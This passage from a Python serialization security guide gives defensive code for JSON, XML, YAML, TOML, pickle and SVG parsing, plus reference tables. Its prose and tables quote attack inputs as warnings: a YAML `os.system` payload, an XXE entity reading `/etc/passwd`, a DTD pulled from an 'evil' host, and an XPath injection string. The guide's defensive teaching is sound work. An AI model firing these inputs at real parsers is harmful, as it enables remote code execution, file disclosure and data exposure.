def loads_no_duplicate_keys(raw_json: str) -> Any:
    """Parses JSON and raises ValueError if any object contains duplicate keys."""
    def _reject_dupes(pairs: List[Tuple[str, Any]]) -> Dict[str, Any]:
        result: Dict[str, Any] = {}
        for key, value in pairs:
            if key in result:
                raise ValueError(f"Duplicate JSON key detected: {key!r}")
            result[key] = value
        return result

    return json.loads(raw_json, object_pairs_hook=_reject_dupes)
```

### Scenario 3: Canonical JSON Serialization for Cryptographic Hashing & HMAC Signing
*Why*: Standard `json.dumps({"b": 1, "a": 2})` vs `json.dumps({"a": 2, "b": 1})` produces different byte strings and therefore different HMAC/SHA-256 signatures! Canonical JSON enforces `sort_keys=True`, `separators=(",", ":")`, `allow_nan=False`, and `ensure_ascii=False`.

```python
import hashlib
import json
from typing import Any


def canonical_json_bytes(payload: Any) -> bytes:
    """Produces deterministic UTF-8 JSON bytes suitable for HMAC/signing."""
    return json.dumps(
        payload,
        sort_keys=True,
        separators=(",", ":"),
        ensure_ascii=False,
        allow_nan=False,
    ).encode("utf-8")


def payload_sha256(payload: Any) -> str:
    """Returns deterministic SHA-256 hex digest of a JSON-serializable structure."""
    return hashlib.sha256(canonical_json_bytes(payload)).hexdigest()
```

### Scenario 4: Unified `orjson` / Stdlib `json` High-Speed Adapter
*Why*: Uses `orjson` (SIMD UTF-8 + Rust `ryu`) when installed, falling back seamlessly to stdlib `json` with identical `bytes` output and `allow_nan=False` semantics.

```python
import json
from dataclasses import asdict, is_dataclass
from datetime import date, datetime
from decimal import Decimal
from typing import Any
from uuid import UUID

try:
    import orjson  # type: ignore[import-not-found]
    HAS_ORJSON = True
except ImportError:
    HAS_ORJSON = False


def _stdlib_default(obj: Any) -> Any:
    if is_dataclass(obj) and not isinstance(obj, type):
        return asdict(obj)
    if isinstance(obj, (datetime, date)):
        return obj.isoformat()
    if isinstance(obj, (UUID, Decimal)):
        return str(obj)
    raise TypeError(f"Object of type {type(obj).__name__} is not JSON serializable")


def fast_dumps_bytes(obj: Any) -> bytes:
    """Serializes `obj` to UTF-8 JSON bytes using orjson if available, else stdlib json."""
    if HAS_ORJSON:
        return orjson.dumps(obj, default=_stdlib_default)
    return json.dumps(
        obj,
        default=_stdlib_default,
        allow_nan=False,
        separators=(",", ":"),
        ensure_ascii=False,
    ).encode("utf-8")


def fast_loads(raw: bytes | str) -> Any:
    if HAS_ORJSON:
        return orjson.loads(raw)
    return json.loads(raw)
```

### Scenario 5: Hardened `lxml` Parser + Streaming `iterparse` Sibling Cleanup
*Why*: Combines `lxml`'s C-level XXE/network protections with proper `getprevious()` memory reclamation for multi-GB XML files.

```python
from pathlib import Path
from typing import Dict, Iterator


def stream_xml_lxml_safe(xml_path: Path, tag: str) -> Iterator[Dict[str, str]]:
    """
    Streams large XML files safely using lxml (if installed):
    - Disables entity resolution, DTD loading, and network access.
    - Frees both children AND preceding siblings to keep RAM O(1).
    """
    from lxml import etree  # type: ignore[import-not-found]

    context = etree.iterparse(
        str(xml_path),
        events=("end",),
        tag=tag,
        resolve_entities=False,
        no_network=True,
        dtd_validation=False,
        load_dtd=False,
        huge_tree=False,
    )
    for _event, elem in context:
        yield {child.tag: (child.text or "").strip() for child in elem}
        elem.clear()
        while elem.getprevious() is not None:
            del elem.getparent()[0]
```

### Scenario 6: `RestrictedUnpickler` — Defense-in-Depth When Legacy Pickle Is Unavoidable
*Why*: If migrating a legacy system that still reads existing `.pkl` files, override `pickle.Unpickler.find_class()` with a strict `(module, name)` allowlist so `os.system` / `subprocess` / `eval` can never be imported.

```python
import io
import pickle
from typing import Any, Set, Tuple

SAFE_PICKLE_GLOBALS: Set[Tuple[str, str]] = {
    ("builtins", "dict"),
    ("builtins", "list"),
    ("builtins", "set"),
    ("builtins", "tuple"),
    ("datetime", "datetime"),
    ("decimal", "Decimal"),
}


class RestrictedUnpickler(pickle.Unpickler):
    """Allows unpickling ONLY explicitly allowlisted safe types."""
    def find_class(self, module: str, name: str) -> Any:
        if (module, name) not in SAFE_PICKLE_GLOBALS:
            raise pickle.UnpicklingError(f"Blocked unsafe pickle global: {module}.{name}")
        return super().find_class(module, name)


def safe_restricted_loads(data: bytes) -> Any:
    return RestrictedUnpickler(io.BytesIO(data)).load()
```

### Scenario 7: XML Namespace-Aware Parsing & Attribute Extraction
*Why*: Real-world SOAP, SAML, RSS, and Maven `pom.xml` files use XML namespaces (`xmlns="http://..."`), which turn `elem.tag` into `"{http://...}Item"` and break naive `elem.find("Item")` calls!

```python
import xml.etree.ElementTree as ET
from typing import Dict, List


def extract_namespaced_items(xml_text: str) -> List[Dict[str, str]]:
    """Parses XML with an explicit namespace map instead of brittle string slicing."""
    import defusedxml.ElementTree as SafeET  # type: ignore[import-not-found]

    root = SafeET.fromstring(xml_text)
    ns = {"inv": "https://example.com/ns/invoice"}
    items: List[Dict[str, str]] = []

    for node in root.findall(".//inv:Item", ns):
        items.append({
            "sku": node.attrib.get("sku", ""),
            "qty": (node.findtext("inv:Qty", default="0", namespaces=ns)).strip(),
            "price": (node.findtext("inv:Price", default="0.00", namespaces=ns)).strip(),
        })
    return items
```

### Scenario 8: Deterministic XML Serialization & Pretty-Printing (`ET.indent` in Python 3.9+)
*Why*: Older Python required `minidom.toprettyxml()` (which introduced extra blank text nodes). Python 3.9+ includes `ET.indent(tree, space="  ")` natively!

```python
import xml.etree.ElementTree as ET
from typing import Dict


def build_pretty_xml(root_tag: str, fields: Dict[str, str]) -> str:
    """Builds a clean, indented XML document using Python 3.9+ ET.indent."""
    root = ET.Element(root_tag)
    for key in sorted(fields):
        child = ET.SubElement(root, key)
        child.text = str(fields[key])
    ET.indent(root, space="  ")
    return ET.tostring(root, encoding="unicode", xml_declaration=True)
```

### Scenario 9: Deep JSON Flattening & Unflattening for Analytics / CSV Export
*Why*: Converts nested API JSON (`{"user": {"addr": {"zip": "98101"}}}`) into flat `{"user.addr.zip": "98101"}` rows for CSV/SQL ingestion.

```python
from typing import Any, Dict


def flatten_json(obj: Any, prefix: str = "", sep: str = ".") -> Dict[str, Any]:
    """Flattens nested dicts/lists into a single-level dict with dotted keys."""
    out: Dict[str, Any] = {}
    if isinstance(obj, dict):
        for k, v in obj.items():
            new_key = f"{prefix}{sep}{k}" if prefix else str(k)
            out.update(flatten_json(v, new_key, sep))
    elif isinstance(obj, list):
        for idx, item in enumerate(obj):
            new_key = f"{prefix}[{idx}]"
            out.update(flatten_json(item, new_key, sep))
    else:
        out[prefix] = obj
    return out
```

### Scenario 10: `tomllib` Config Loader with Environment Override & Schema Validation
*Why*: Python 3.11+ includes `tomllib` in the stdlib (read-only). Combining `tomllib.load()` with strict key/type validation catches typos in `pyproject.toml` or `settings.toml` at startup.

```python
import tomllib
from dataclasses import dataclass
from pathlib import Path


@dataclass(frozen=True, slots=True)
class ServiceConfig:
    host: str
    port: int
    workers: int


def load_service_config(toml_path: Path) -> ServiceConfig:
    """Loads and strictly validates a TOML config file using stdlib tomllib."""
    with open(toml_path, "rb") as f:  # Note: tomllib.load() requires binary mode "rb"!
        raw = tomllib.load(f)

    srv = raw.get("server")
    if not isinstance(srv, dict):
        raise ValueError("Missing [server] table in TOML config")

    port = srv.get("port", 8080)
    workers = srv.get("workers", 4)
    if not isinstance(port, int) or not (1 <= port <= 65535):
        raise ValueError(f"Invalid server.port: {port!r}")
    if not isinstance(workers, int) or workers < 1:
        raise ValueError(f"Invalid server.workers: {workers!r}")

    return ServiceConfig(
        host=str(srv.get("host", "127.0.0.1")),
        port=port,
        workers=workers,
    )
```

### Scenario 11: Parsing Concatenated (Non-Newline) JSON Streams via `JSONDecoder.raw_decode()`
*Why*: Some APIs and Docker/Kubernetes streams emit back-to-back JSON objects (`{"a":1}{"b":2}`) without newlines, which causes `json.loads()` to fail with `Extra data`.

```python
import json
from typing import Any, Iterator


def iter_concatenated_json(buffer: str) -> Iterator[Any]:
    """Parses back-to-back JSON values from a single string using raw_decode()."""
    decoder = json.JSONDecoder()
    pos = 0
    length = len(buffer)
    while pos < length:
        # Skip whitespace between JSON documents
        while pos < length and buffer[pos].isspace():
            pos += 1
        if pos >= length:
            break
        obj, next_pos = decoder.raw_decode(buffer, pos)
        yield obj
        pos = next_pos
```

### Scenario 12: Bounded-Depth & Bounded-Size JSON Guard (DoS Prevention)
*Why*: Deeply nested JSON (`"[" * 50_000 + "]" * 50_000`) crashes CPython's recursive `_json` C parser with `RecursionError` or exhausts stack memory, and multi-megabyte payloads stall worker threads.

```python
import json
from typing import Any


def safe_loads_bounded(raw_bytes: bytes, max_bytes: int = 2 * 1024 * 1024, max_depth: int = 64) -> Any:
    """
    Guards against oversized payloads and deeply nested JSON DoS before/during parsing.
    """
    if len(raw_bytes) > max_bytes:
        raise ValueError(f"JSON payload too large: {len(raw_bytes):,} B > {max_bytes:,} B")

    data = json.loads(raw_bytes.decode("utf-8"))

    # Iterative depth check (avoids Python recursion limit!)
    stack: list[tuple[Any, int]] = [(data, 1)]
    while stack:
        node, depth = stack.pop()
        if depth > max_depth:
            raise ValueError(f"JSON nesting depth exceeded limit ({max_depth})")
        if isinstance(node, dict):
            for v in node.values():
                if isinstance(v, (dict, list)):
                    stack.append((v, depth + 1))
        elif isinstance(node, list):
            for v in node:
                if isinstance(v, (dict, list)):
                    stack.append((v, depth + 1))
    return data
```

### Scenario 13: YAML Security (`yaml.safe_load` vs `yaml.load` RCE & Alias Bomb)
*Why*: PyYAML's `yaml.load(text, Loader=yaml.Loader)` executes arbitrary Python via `!!python/object/apply:os.system ["id"]`! Even `yaml.safe_load()` is vulnerable to YAML Alias Bombs (Billion Laughs via `&a` / `*a` anchors) unless payload size is capped.

```python
from typing import Any


def parse_yaml_safely(raw_yaml: str, max_bytes: int = 512 * 1024) -> Any:
    """
    Parses YAML with size cap and PyYAML's CSafeLoader/SafeLoader.
    Never uses UnsafeLoader or FullLoader on untrusted input.
    """
    if len(raw_yaml.encode("utf-8")) > max_bytes:
        raise ValueError("YAML payload exceeds safety size limit")
    import yaml  # type: ignore[import-not-found]

    loader = getattr(yaml, "CSafeLoader", yaml.SafeLoader)
    return yaml.load(raw_yaml, Loader=loader)
```

### Scenario 14: Compressed NDJSON Storage (`.jsonl.gz` Streaming)
*Why*: JSON text compresses **5x–10x** with `gzip`. Streaming directly through `gzip.open(..., "rt")` processes 10 GB of archived events in ~10 MB RAM.

```python
import gzip
import json
from pathlib import Path
from typing import Any, Dict, Iterable, Iterator


def write_jsonl_gz(path: Path, records: Iterable[Dict[str, Any]]) -> int:
    """Streams records into a gzip-compressed NDJSON archive."""
    count = 0
    with gzip.open(path, "wt", encoding="utf-8", compresslevel=6) as gz:
        for rec in records:
            gz.write(json.dumps(rec, allow_nan=False, separators=(",", ":")))
            gz.write("\n")
            count += 1
    return count


def read_jsonl_gz(path: Path) -> Iterator[Dict[str, Any]]:
    """Streams records back out of a .jsonl.gz archive in O(1) memory."""
    with gzip.open(path, "rt", encoding="utf-8") as gz:
        for line in gz:
            s = line.strip()
            if s:
                yield json.loads(s)
```

### Scenario 15: Custom `JSONEncoder` for `Enum`, `Path`, `set`, `bytes` (Base64) & `Decimal`
*Why*: Centralizes domain-type serialization so individual endpoints don't scatter ad-hoc `str()` conversions.

```python
import base64
import json
from datetime import date, datetime
from decimal import Decimal
from enum import Enum
from pathlib import Path
from typing import Any
from uuid import UUID


class DomainJsonEncoder(json.JSONEncoder):
    """Handles common Python domain types cleanly without mutating input objects."""
    def default(self, o: Any) -> Any:
        if isinstance(o, Enum):
            return o.value
        if isinstance(o, (datetime, date)):
            return o.isoformat()
        if isinstance(o, (UUID, Path)):
            return str(o)
        if isinstance(o, Decimal):
            return str(o)  # Preserves exact decimal precision across JS/JSON
        if isinstance(o, (set, frozenset)):
            return sorted(o, key=str)
        if isinstance(o, (bytes, bytearray)):
            return base64.b64encode(bytes(o)).decode("ascii")
        return super().default(o)
```

### Scenario 16: `xml.sax` Event-Driven Zero-DOM Parser for Massive Flat Feeds
*Why*: When you only need to filter/aggregate a few fields from a 5 GB XML dump, SAX never builds *any* `Element` objects in memory.

```python
import io
import xml.sax
import xml.sax.handler
from typing import Dict, List


class _OrderSaxHandler(xml.sax.handler.ContentHandler):
    def __init__(self) -> None:
        super().__init__()
        self.orders: List[Dict[str, str]] = []
        self._current: Dict[str, str] | None = None
        self._active_tag: str | None = None
        self._buf: List[str] = []

    def startElement(self, name: str, attrs: xml.sax.xmlreader.AttributesImpl) -> None:
        if name == "Order":
            self._current = {"id": attrs.get("id", "")}
        elif self._current is not None:
            self._active_tag = name
            self._buf.clear()

    def characters(self, content: str) -> None:
        if self._active_tag is not None:
            self._buf.append(content)

    def endElement(self, name: str) -> None:
        if name == "Order" and self._current is not None:
            self.orders.append(self._current)
            self._current = None
        elif self._current is not None and self._active_tag == name:
            self._current[name] = "".join(self._buf).strip()
            self._active_tag = None


def parse_orders_sax(xml_text: str) -> List[Dict[str, str]]:
    """Parses <Order> elements with zero DOM tree allocation (for trusted XML)."""
    handler = _OrderSaxHandler()
    parser = xml.sax.make_parser()
    # Disable external entities on expat SAX parser
    parser.setFeature(xml.sax.handler.feature_external_ges, False)
    parser.setFeature(xml.sax.handler.feature_external_pes, False)
    parser.setContentHandler(handler)
    parser.parse(io.StringIO(xml_text))
    return handler.orders
```

### Scenario 17: Length-Prefixed Binary Framing (`struct`) Around JSON/MsgPack Payloads
*Why*: Over raw TCP sockets or pipes, JSON has no message boundaries (`recv(4096)` can return half a JSON object or 2 objects!). Prefixing each frame with a 4-byte big-endian length (`>I`) solves framing cleanly.

```python
import json
import struct
from typing import Any, Tuple


def encode_framed_json(payload: Any) -> bytes:
    """Packs a 4-byte big-endian length header + UTF-8 JSON body."""
    body = json.dumps(payload, allow_nan=False, separators=(",", ":")).encode("utf-8")
    return struct.pack(">I", len(body)) + body


def decode_framed_json(stream_bytes: bytes, max_frame_bytes: int = 10 * 1024 * 1024) -> Tuple[Any, bytes]:
    """Decodes one length-prefixed JSON frame and returns (obj, remaining_bytes)."""
    if len(stream_bytes) < 4:
        raise ValueError("Incomplete 4-byte frame header")
    (length,) = struct.unpack(">I", stream_bytes[:4])
    if length > max_frame_bytes:
        raise ValueError(f"Frame length {length} exceeds max {max_frame_bytes}")
    if len(stream_bytes) < 4 + length:
        raise ValueError("Incomplete frame body")
    obj = json.loads(stream_bytes[4: 4 + length].decode("utf-8"))
    return obj, stream_bytes[4 + length:]
```

### Scenario 18: JSON Merge Patch (RFC 7396) Implementation in 15 Lines
*Why*: Standard pattern for `PATCH /users/42` APIs where `null` deletes a key, objects merge recursively, and primitives/arrays overwrite.

```python
from copy import deepcopy
from typing import Any


def json_merge_patch(target: Any, patch: Any) -> Any:
    """Applies an RFC 7396 JSON Merge Patch without mutating `target`."""
    if not isinstance(patch, dict):
        return deepcopy(patch)
    result = deepcopy(target) if isinstance(target, dict) else {}
    for key, value in patch.items():
        if value is None:
            result.pop(key, None)
        else:
            result[key] = json_merge_patch(result.get(key), value)
    return result
```

### Scenario 19: RFC 6901 JSON Pointer Resolver (`/items/0/price`)
*Why*: Safely traverses nested JSON structures using standard JSON Pointer paths (`~1` for `/`, `~0` for `~`) without `eval()` or brittle chained `.get()` calls.

```python
from typing import Any


def resolve_json_pointer(doc: Any, pointer: str) -> Any:
    """Resolves an RFC 6901 JSON Pointer like '/users/0/email'."""
    if pointer == "":
        return doc
    if not pointer.startswith("/"):
        raise ValueError(f"JSON Pointer must start with '/': {pointer!r}")

    cur = doc
    for raw_token in pointer.split("/")[1:]:
        token = raw_token.replace("~1", "/").replace("~0", "~")
        if isinstance(cur, dict):
            if token not in cur:
                raise KeyError(f"Missing key {token!r} in pointer {pointer!r}")
            cur = cur[token]
        elif isinstance(cur, list):
            if not token.isdigit():
                raise IndexError(f"Invalid list index {token!r} in pointer {pointer!r}")
            cur = cur[int(token)]
        else:
            raise TypeError(f"Cannot traverse into {type(cur).__name__} at {token!r}")
    return cur
```

### Scenario 20: Strict Typed `dataclass` Deserialization from Untrusted JSON
*Why*: `MyDataclass(**json.loads(body))` silently accepts `port="8080"` (wrong type!), crashes on unexpected keys (`TypeError: unexpected keyword argument`), and skips nested dataclasses.

```python
from dataclasses import dataclass, fields
from typing import Any, Dict


@dataclass(frozen=True, slots=True)
class WebhookEvent:
    event_id: str
    attempt: int
    amount_cents: int

    @classmethod
    def from_json_dict(cls, raw: Dict[str, Any]) -> "WebhookEvent":
        if not isinstance(raw, dict):
            raise TypeError("Expected JSON object")
        allowed = {f.name for f in fields(cls)}
        unknown = set(raw) - allowed
        if unknown:
            raise ValueError(f"Unexpected fields: {sorted(unknown)}")

        event_id = raw.get("event_id")
        attempt = raw.get("attempt")
        amount_cents = raw.get("amount_cents")

        if not isinstance(event_id, str) or not event_id:
            raise ValueError("event_id must be a non-empty string")
        # Note: in Python, isinstance(True, int) is True! Always exclude bool!
        if isinstance(attempt, bool) or not isinstance(attempt, int) or attempt < 1:
            raise ValueError("attempt must be a positive int")
        if isinstance(amount_cents, bool) or not isinstance(amount_cents, int) or amount_cents < 0:
            raise ValueError("amount_cents must be a non-negative int")

        return cls(event_id=event_id, attempt=attempt, amount_cents=amount_cents)
```

### Scenario 21: Lossless XML-to-Dict Converter (Preserving `@attrs`, `#text` & Repeated Elements)
*Why*: Naive XML-to-dict helpers drop XML attributes (`<price currency="USD">10</price>`) or overwrite sibling tags with the same name (`<item>`).

```python
import xml.etree.ElementTree as ET
from typing import Any, Dict


def xml_element_to_dict(elem: ET.Element) -> Any:
    """Converts an ElementTree Element into a lossless dict with @attrs and #text."""
    node: Dict[str, Any] = {}
    for attr_k, attr_v in elem.attrib.items():
        node[f"@{attr_k}"] = attr_v

    children = list(elem)
    text = (elem.text or "").strip()
    if not children and not node:
        return text
    if text:
        node["#text"] = text

    for child in children:
        child_val = xml_element_to_dict(child)
        if child.tag in node:
            if not isinstance(node[child.tag], list):
                node[child.tag] = [node[child.tag]]
            node[child.tag].append(child_val)
        else:
            node[child.tag] = child_val
    return node
```

### Scenario 22: `sqlite3` + JSON1 as a Safe Replacement for `pickle` Local Caches
*Why*: Storing local cache/state with `pickle` risks RCE and breaks across Python version upgrades. Python's built-in `sqlite3` supports `json_extract()` queries, ACID transactions, and concurrent readers!

```python
import json
import sqlite3
from pathlib import Path
from typing import Any


def put_cached_json(db_path: Path, key: str, value: Any) -> None:
    """Stores JSON-serialized state safely in SQLite instead of a pickle file."""
    encoded = json.dumps(value, allow_nan=False, separators=(",", ":"))
    with sqlite3.connect(db_path) as conn:
        conn.execute("CREATE TABLE IF NOT EXISTS kv (k TEXT PRIMARY KEY, v TEXT NOT NULL)")
        conn.execute("INSERT OR REPLACE INTO kv (k, v) VALUES (?, ?)", (key, encoded))
```

---

## 📊 Complete Reference Tables

### Table 1: Python Serialization Formats & Libraries Comparison

| Format / Library | Speed | Output Type | Human-Readable? | Safe on Untrusted Input? | Best Use Case |
| :--- | :---: | :---: | :---: | :---: | :--- |
| `json` (stdlib `_json`) | Medium | `str` | Yes | Yes (cap size/depth) | General APIs, configs, zero-dependency tools |
| `orjson` (Rust + SIMD) | **Very Fast (5–10x)** | `bytes` | Yes | Yes (strict UTF-8/RFC 8259) | High-RPS FastAPI/microservices, dataclasses |
| `msgspec` (C) | **Fastest** | `bytes` | Yes (JSON/MsgPack) | Yes (validates schema in C) | Ultra-low-latency typed JSON/MsgPack services |
| `tomllib` (stdlib 3.11+) | Fast | `dict` (read-only) | Yes | Yes | Config files (`pyproject.toml`, `settings.toml`) |
| `defusedxml` | Medium | `Element` tree | Yes | **Yes** | Untrusted B2B XML, SOAP, RSS, SVG uploads |
| `lxml` (hardened) | **Fast (C)** | `Element` tree | Yes | Only with `resolve_entities=False, no_network=True` | Trusted/large XML, XPath, XSLT, `iterparse` |
| `yaml.safe_load` | Slow | Python primitives | Yes | Only with size/alias cap | Human-edited K8s/CI configs |
| `pickle` | Fast | Binary VM opcodes | No | **NO (Arbitrary RCE!)** | Same-process/same-trust IPC (`multiprocessing`) only |

### Table 2: XML Vulnerability Matrix & `defusedxml` Protections

| Attack Vector | Mechanism | Impact | Mitigation |
| :--- | :--- | :--- | :--- |
| **XXE (External Entity)** | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` | Local file read, SSRF to cloud metadata | `defusedxml` or `resolve_entities=False, no_network=True` |
| **Billion Laughs** | Nested `<!ENTITY>` exponential expansion | OOM crash / 100% CPU DoS from 1 KB XML | `defusedxml` (`forbid_entities=True`) |
| **Quadratic Blowup** | 1 large entity referenced 50,000 times | CPU/RAM exhaustion without nesting | `defusedxml` + payload byte-size cap |
| **DTD Retrieval** | `<!DOCTYPE foo SYSTEM "http://evil/dtd">` | Outbound SSRF / IP leak | `forbid_dtd=True`, `load_dtd=False` |
| **XPath Injection** | Unescaped user input in `root.xpath(...)` | Auth/data bypass in XPath queries | Parameterized XPath variables or `re` allowlist |

### Table 3: `json.dumps()` & `json.loads()` Critical Parameters

| Function | Parameter | Default | Production Recommendation |
| :--- | :--- | :--- | :--- |
| `json.dumps` | `allow_nan` | `True` | **`False`** (strict RFC 8259; prevents `NaN`/`Infinity`) |
| `json.dumps` | `separators` | `(", ", ": ")` | **`(",", ":")`** for wire/disk; `(", ", ": ")` with `indent=2` for humans |
| `json.dumps` | `ensure_ascii` | `True` | **`False`** for UTF-8 APIs (smaller payloads for non-ASCII text) |
| `json.dumps` | `sort_keys` | `False` | **`True`** when hashing/signing or diffing configs |
| `json.loads` | `parse_float` | `float` | **`Decimal`** for financial/monetary amounts |
| `json.loads` | `object_pairs_hook` | `None` | Custom hook to reject duplicate keys or preserve order/validate |

### Table 4: `pickle` Protocols & Dangerous Opcodes

| Protocol / Opcode | Python Version / Role | Security / Performance Note |
| :--- | :--- | :--- |
| Protocol `0`–`2` | Legacy ASCII / early binary | Slow; larger payloads |
| Protocol `4` (Python 3.4+) | Supports >4 GB objects, framing | Default in Python 3.8–3.13 (`HIGHEST_PROTOCOL = 5` in 3.8+) |
| Protocol `5` (Python 3.8+) | Out-of-band zero-copy `PickleBuffer` | Best for NumPy/Arrow IPC between trusted workers |
| `GLOBAL` / `STACK_GLOBAL` | Imports `module.attr` onto VM stack | Attackers use `os.system`, `posix.system`, `builtins.eval` |
| `REDUCE` / `NEWOBJ` | Calls callable with args from stack | Executes arbitrary Python functions during `pickle.loads()` |

---

## 🔍 Advanced Serialization Patterns: SVG/XML Sanitization, `JSON` Structural Diffing, Schema Validation & `pickle` Optimization

### Scenario 23: Sanitizing Untrusted SVG Uploads (XML + XSS Defense)
*Why*: `.svg` files are XML documents! Uploading an SVG containing `<script>`, `onload=`, or `<!ENTITY>` executes JavaScript in users' browsers (Stored XSS) or XXE on your server.

```python
import xml.etree.ElementTree as ET
from typing import Set

ALLOWED_SVG_TAGS: Set[str] = {"svg", "g", "path", "rect", "circle", "line", "polygon", "polyline"}
FORBIDDEN_SVG_ATTR_PREFIX = "on"  # Blocks onload, onclick, onerror, etc.


def sanitize_svg(svg_text: str) -> str:
    """Parses SVG with defusedxml, strips dangerous tags/events/hrefs, and re-serializes."""
    import defusedxml.ElementTree as SafeET  # type: ignore[import-not-found]

    root = SafeET.fromstring(svg_text)

    def _strip_ns(tag: str) -> str:
        return tag.split("}", 1)[-1] if "}" in tag else tag

    def _clean(elem: ET.Element) -> bool:
        local = _strip_ns(elem.tag).lower()
        if local not in ALLOWED_SVG_TAGS:
            return False
        for attr in list(elem.attrib):
            attr_name = _strip_ns(attr).lower()
            val = elem.attrib[attr].strip().lower()
            if attr_name.startswith(FORBIDDEN_SVG_ATTR_PREFIX) or "javascript:" in val:
                del elem.attrib[attr]
        for child in list(elem):
            if not _clean(child):
                elem.remove(child)
        return True

    if not _clean(root):
        raise ValueError("Root element is not a valid <svg>")
    return ET.tostring(root, encoding="unicode")
```

### Scenario 24: Structural JSON Diffing for Audit Logs & Config Drift Detection
*Why*: Diffing raw JSON text fails when keys are reordered or formatting changes. Recursive structural diffing reports exact `(path, old_val, new_val)` changes.

```python
from typing import Any, List, Tuple


def diff_json_structures(old: Any, new: Any, path: str = "$") -> List[Tuple[str, Any, Any]]:
    """Returns a list of (json_path, old_value, new_value) differences."""
    diffs: List[Tuple[str, Any, Any]] = []
    if type(old) is not type(new):
        return [(path, old, new)]
    if isinstance(old, dict):
        for key in sorted(set(old) | set(new)):
            child_path = f"{path}.{key}"
            if key not in old:
                diffs.append((child_path, "<MISSING>", new[key]))
            elif key not in new:
                diffs.append((child_path, old[key], "<DELETED>"))
            else:
                diffs.extend(diff_json_structures(old[key], new[key], child_path))
    elif isinstance(old, list):
        for idx in range(max(len(old), len(new))):
            child_path = f"{path}[{idx}]"
            if idx >= len(old):
                diffs.append((child_path, "<MISSING>", new[idx]))
            elif idx >= len(new):
                diffs.append((child_path, old[idx], "<DELETED>"))
            else:
                diffs.extend(diff_json_structures(old[idx], new[idx], child_path))
    elif old != new:
        diffs.append((path, old, new))
    return diffs
```

### Scenario 25: `orjson` Option Bitmask Patterns (`OPT_SORT_KEYS | OPT_UTC_Z | OPT_NON_STR_KEYS`)
*Why*: `orjson` uses integer bitmask flags for zero-overhead serialization tuning.

```python
from datetime import datetime, timezone
from typing import Any


def dumps_orjson_canonical(payload: Any) -> bytes:
    """
    Produces sorted, RFC 3339 'Z'-normalized UTC JSON bytes with orjson
    (falls back to stdlib json if orjson is not installed).
    """
    try:
        import orjson  # type: ignore[import-not-found]
        return orjson.dumps(
            payload,
            option=orjson.OPT_SORT_KEYS | orjson.OPT_UTC_Z | orjson.OPT_STRICT_INTEGER,
        )
    except ImportError:
        import json
        return json.dumps(
            payload,
            sort_keys=True,
            separators=(",", ":"),
            allow_nan=False,
            default=lambda o: o.astimezone(timezone.utc).isoformat().replace("+00:00", "Z")
            if isinstance(o, datetime) else str(o),
        ).encode("utf-8")
```

### Scenario 26: Optimizing Trusted Internal Pickles (`pickletools.optimize` + Protocol 5)
*Why*: When passing large NumPy/byte buffers between trusted `multiprocessing` workers on the same host, `pickle.HIGHEST_PROTOCOL` (5) + `pickletools.optimize()` removes unused `MEMO` opcodes, shrinking payload size by 10–30%.

```python
import pickle
import pickletools
from typing import Any


def dumps_optimized_trusted_pickle(obj: Any) -> bytes:
    """Serializes with Protocol 5 and strips unused MEMO opcodes (trusted IPC only!)."""
    raw = pickle.dumps(obj, protocol=pickle.HIGHEST_PROTOCOL)
    return pickletools.optimize(raw)
```

### Scenario 27: `configparser` (INI) vs `tomllib` (TOML) — Avoiding INI Type-Coercion Pitfalls
*Why*: Legacy `.ini` files parsed by `configparser` treat **every** value as `str` (requiring `.getint()`, `.getboolean()`), have no arrays/nested tables, and interpolate `%` signs (crashing on passwords containing `%` unless `RawConfigParser` is used!).

```python
import configparser
from typing import Dict


def read_ini_without_percent_crash(ini_text: str) -> Dict[str, Dict[str, str]]:
    """Uses RawConfigParser so '%' in passwords/URLs does not trigger InterpolationSyntaxError."""
    cp = configparser.RawConfigParser()
    cp.read_string(ini_text)
    return {section: dict(cp.items(section)) for section in cp.sections()}
```

### Scenario 28: Streaming JSON Array Splitter (Converting Huge `[ {...}, {...} ]` to NDJSON)
*Why*: When a legacy vendor sends a 1 GB JSON file wrapped in `[ ... ]`, you can stream top-level objects with `JSONDecoder.raw_decode()` on chunked reads without loading the whole file!

```python
import json
from typing import Any, Iterator, TextIO


def stream_json_array_elements(stream: TextIO, chunk_size: int = 65536) -> Iterator[Any]:
    """
    Incrementally yields elements from a top-level JSON array `[obj1, obj2, ...]`
    without loading the entire array into memory at once.
    """
    decoder = json.JSONDecoder()
    buf = ""
    pos = 0

    # Seek opening '['
    while True:
        chunk = stream.read(chunk_size)
        if not chunk:
            return
        buf += chunk
        stripped = buf.lstrip()
        if stripped:
            if not stripped.startswith("["):
                raise ValueError("Expected top-level JSON array '['")
            pos = len(buf) - len(stripped) + 1
            break

    while True:
        while True:
            while pos < len(buf) and (buf[pos].isspace() or buf[pos] == ","):
                pos += 1
            if pos < len(buf):
                break
            chunk = stream.read(chunk_size)
            if not chunk:
                return
            buf = buf[pos:] + chunk
            pos = 0

        if buf[pos] == "]":
            return

        while True:
            try:
                obj, next_pos = decoder.raw_decode(buf, pos)
                yield obj
                pos = next_pos
                break
            except json.JSONDecodeError:
                chunk = stream.read(chunk_size)
                if not chunk:
                    raise ValueError("Truncated JSON array stream")
                buf = buf[pos:] + chunk
                pos = 0
```

### Scenario 29: Parameterized `lxml` XPath Queries (Preventing XPath Injection)
*Why*: Formatting user input directly into `root.xpath(f"//user[@name='{name}']")` allows an attacker to pass `' or '1'='1` and dump all records. Always pass `$var` bindings!

```python
from typing import List


def find_users_by_role_safe(xml_bytes: bytes, role: str) -> List[str]:
    """Queries XML using lxml parameterized XPath variables (zero injection risk)."""
    from lxml import etree  # type: ignore[import-not-found]

    parser = etree.XMLParser(resolve_entities=False, no_network=True, dtd_validation=False)
    root = etree.fromstring(xml_bytes, parser=parser)
    # `$target_role` is bound safely by libxml2; never string-interpolated
    matches = root.xpath("//user[@role = $target_role]/@id", target_role=role)
    return [str(m) for m in matches]
```

### Scenario 30: Sanitizing Dirty Upstream `NaN`/`Infinity` in JSON Payloads
*Why*: Some Python/Pandas services emit non-standard `NaN` or `Infinity` in JSON. Before forwarding to PostgreSQL `jsonb` or a strict browser client, scrub them via `parse_constant`.

```python
import json
from typing import Any


def loads_scrubbing_nonfinite(raw_json: str) -> Any:
    """Replaces non-RFC8259 NaN/Infinity/-Infinity tokens with None (JSON null)."""
    return json.loads(raw_json, parse_constant=lambda _const: None)
```

### Scenario 31: Avoiding `dataclasses.asdict()` Overhead in Hot Loops
*Why*: `dataclasses.asdict()` performs a **deep recursive copy** of every field, list, and dict—up to 10x slower than a direct dict comprehension or `orjson.dumps(dc)`!

```python
from dataclasses import dataclass
